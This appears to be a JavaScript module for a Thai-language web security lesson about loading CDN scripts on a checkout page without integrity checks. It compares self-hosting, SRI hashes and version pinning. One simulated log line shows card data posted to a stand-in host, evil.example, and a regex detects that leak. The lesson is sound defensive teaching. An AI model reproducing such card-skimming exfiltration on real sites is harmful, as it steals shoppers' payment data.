/* หัวข้อ: โหลด script จากที่อื่นโดยไม่ตรวจไฟล์  ค่า integrity เป็นของ jQuery 3.7.1 จริง ผลของเบราว์เซอร์ลองใน Chromium */
(() => {
const {host, home, page, diff, madeUp, topic} = window.SHOP;
const hash = 'sha384-1H217gwSVyLSIfaLxHbE7dRb3v4mYCKbpQvzx0cegeju1MVsGrX5xXxAvs/HgeFs', file = 'https://cdn.example.net/jquery-3.7.1.min.js';
const pay = (note, bad) => page(`<h1>ชำระเงิน</h1><label>เลขบัตร<i>4111 1111 ••••</i></label><p>${bad ? `<mark>${note}</mark>` : note}</p><span class="b">จ่าย 590 บาท</span>`);
topic('no-sri', [{id: 'html', name: 'HTML', osName: '', prompt: '$ '}], P => ({
  title: 'โหลด script <span class="nw">จากที่อื่น</span>โดยไม่ตรวจไฟล์',
  foot: madeUp + 'ค่า integrity เป็นของ jQuery 3.7.1 จริง และลองผลของเบราว์เซอร์ใน Chromium แล้ว',
  todo: [['ไล่ดูว่าเว็บโหลด script จากโดเมนไหนบ้าง', 'grep -rnE "<script[^>]+src=\\"(https?:)?//" --include=*.html --include=*.php .'], ['ตัวที่ไม่ได้ใช้แล้ว ลบทิ้ง ตัวที่เหลือเอามาไว้ในเว็บของเรา หรือใส่ integrity'], ['สร้างค่า integrity จากไฟล์ที่ตรวจแล้ว', 'curl -s https://cdn.example.net/lib.min.js | openssl dgst -sha384 -binary | openssl base64 -A'], ['เปิดทุกหน้าแล้วดูใน console ว่าไม่มี script โดนบล็อกผิด']],
  notes: [['ไฟล์ที่เปลี่ยนเองได้', 'script ของ Google Analytics หรือปุ่มโซเชียลเปลี่ยนเนื้อไฟล์บ่อย ใส่ integrity ไม่ได้ ให้จำกัดด้วย CSP แทน'], ['ลืม crossorigin', 'ถ้าโหลดจากโดเมนอื่นแล้วไม่มี <code>crossorigin="anonymous"</code> เบราว์เซอร์จะตรวจไม่ได้และไม่รัน script'], ['หน้าจ่ายเงินสำคัญที่สุด', 'มาตรฐาน PCI DSS 4 ให้คุมและตรวจ script ทุกตัวในหน้าจ่ายเงิน']],
  paths: [{path: '/hacked', label: 'วันที่ไฟล์บน CDN โดนแก้', check: 'script ที่โดนแก้ไม่ทำงานในเว็บเรา'}, {path: '/normal', label: 'วันปกติ'}],
  before: {text: 'เว็บเชื่อไฟล์จากคนอื่นเต็มที่ ถ้าที่นั่นโดนเจาะ เว็บเราโดนด้วยทันที', see: [['bad', 'เลขบัตรถูกส่งไปที่อื่น'], ['ok', 'จ่ายเงินได้ปกติ']]},
  options: [
    {id: 'self', best: true, title: 'เก็บไฟล์ไว้ในเว็บของเรา', note: 'ไม่ต้องพึ่ง CDN ของคนอื่น', result: 'CDN จะโดนอะไรก็ไม่กระทบเว็บเรา', see: [['ok', 'ไม่ได้โหลดจากที่นั่นแล้ว'], ['ok', 'จ่ายเงินได้ปกติ']], files: [diff('checkout.html')`
-<script src="${file}"></script>
+<script src="/assets/jquery-3.7.1.min.js"></script>`], run: [['sudo cp jquery-3.7.1.min.js /var/www/shop/assets/'], ['sudo cp checkout.html /var/www/shop/']]},
    {id: 'sri', title: 'ใส่ integrity', note: 'เบราว์เซอร์ตรวจไฟล์ก่อนรันทุกครั้ง', result: 'ไฟล์ที่โดนแก้จะไม่รัน แต่ส่วนที่ใช้ไฟล์นั้นจะหยุดทำงานจนกว่าจะแก้', see: [['ok', 'เบราว์เซอร์ไม่ยอมรัน'], ['ok', 'จ่ายเงินได้ปกติ']], files: [diff('checkout.html')`
-<script src="${file}"></script>
+<script src="${file}"
+        integrity="${hash}"
+        crossorigin="anonymous"></script>`], run: [['sudo cp checkout.html /var/www/shop/']]},
    {id: 'pin', useless: true, title: 'ระบุเลขรุ่นให้ชัด', note: 'ไม่ใช้ลิงก์ latest', result: 'กันของใหม่ที่ไม่ได้ตั้งใจ แต่ไฟล์เลขรุ่นเดิมก็โดนแก้ได้', see: [['bad', 'ไฟล์ชื่อเดิม แต่ข้างในเปลี่ยน'], ['ok', 'จ่ายเงินได้ปกติ']], files: [diff('checkout.html')`
-<script src="https://cdn.example.net/jquery-latest.min.js"></script>
+<script src="${file}"></script>`], run: [['sudo cp checkout.html /var/www/shop/']]}],
  respond(opt, path) {
    const url = host + '/checkout';
    if (path === '/normal') return {url, body: pay('ข้อมูลส่งไปที่ร้านเท่านั้น'), line: '# วันปกติ\nPOST https://' + host + '/pay'};
    if (opt === 'self') return {url, body: pay('ข้อมูลส่งไปที่ร้านเท่านั้น'), line: '# วันที่ CDN โดนแก้\nPOST https://' + host + '/pay'};
    if (opt === 'sri') return {url, body: pay('ตัวช่วยกรอกเลขบัตรหยุดทำงาน แต่ไม่มีข้อมูลหลุด'), line: `# วันที่ CDN โดนแก้\nFailed to find a valid digest in the 'integrity' attribute for resource '${file}'. The resource has been blocked.\nPOST https://${host}/pay`};
    return {url, bad: true, body: pay('เลขบัตรถูกส่งไป evil.example ด้วย', true), line: `# วันที่ CDN โดนแก้\nPOST https://evil.example/collect   card=4111111111111111\nPOST https://${host}/pay`};
  },
  leaks: /POST https:\/\/evil\.example.*/g}));
})();
